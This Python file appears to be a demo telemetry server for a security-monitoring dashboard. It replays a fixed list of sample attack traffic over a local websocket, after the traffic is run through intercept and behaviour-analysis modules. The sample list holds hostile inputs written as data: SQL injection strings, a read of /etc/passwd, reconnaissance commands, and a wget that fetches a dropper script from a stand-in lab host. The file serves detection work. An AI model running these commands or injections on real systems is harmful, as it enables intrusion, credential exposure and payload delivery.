import asyncio
import json
import os
import random
import sys
import websockets
from websockets.exceptions import ConnectionClosed

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if PROJECT_ROOT not in sys.path:
    sys.path.insert(0, PROJECT_ROOT)

from analysis.behavior import assess_behavior
from network.interceptor import intercept_event

SAMPLE_TRAFFIC = [
    ("192.168.1.105", "whoami && uname -a", "SES-101"),
    ("10.0.0.42", "SELECT * FROM users WHERE username='admin' OR 1=1;--", "SES-102"),
    ("172.16.0.19", "cat /etc/passwd", "SES-103"),
    ("192.168.1.88", "ls -la /var/www/html", "SES-104"),
    ("10.0.0.77", "UNION SELECT NULL, version(), user()--", "SES-105"),
    ("192.168.1.105", "wget http://lab-test.local/dropper.sh -O /tmp/run.sh", "SES-101"),
]


async def telemetry_handler(websocket):
    idx = 0
    try:
        while True:
            ip, raw_payload, session_id = SAMPLE_TRAFFIC[idx % len(SAMPLE_TRAFFIC)]
            idx += 1

            intercepted = intercept_event(ip, raw_payload, session_id)
            enriched = assess_behavior(intercepted)

            payload = {
                **enriched,
                "command": enriched["payload"],
                "sql_query": enriched["payload"] if enriched["event_type"] == "sql_probe" else "N/A",
            }

            await websocket.send(json.dumps(payload))
            await asyncio.sleep(random.uniform(1.5, 3.0))
    except ConnectionClosed:
        pass


async def main():
    port = 8766
    async with websockets.serve(telemetry_handler, "127.0.0.1", port):
        print(f"WebSocket Telemetry Server running on ws://127.0.0.1:{port}")
        await asyncio.Future()


if __name__ == "__main__":
    asyncio.run(main())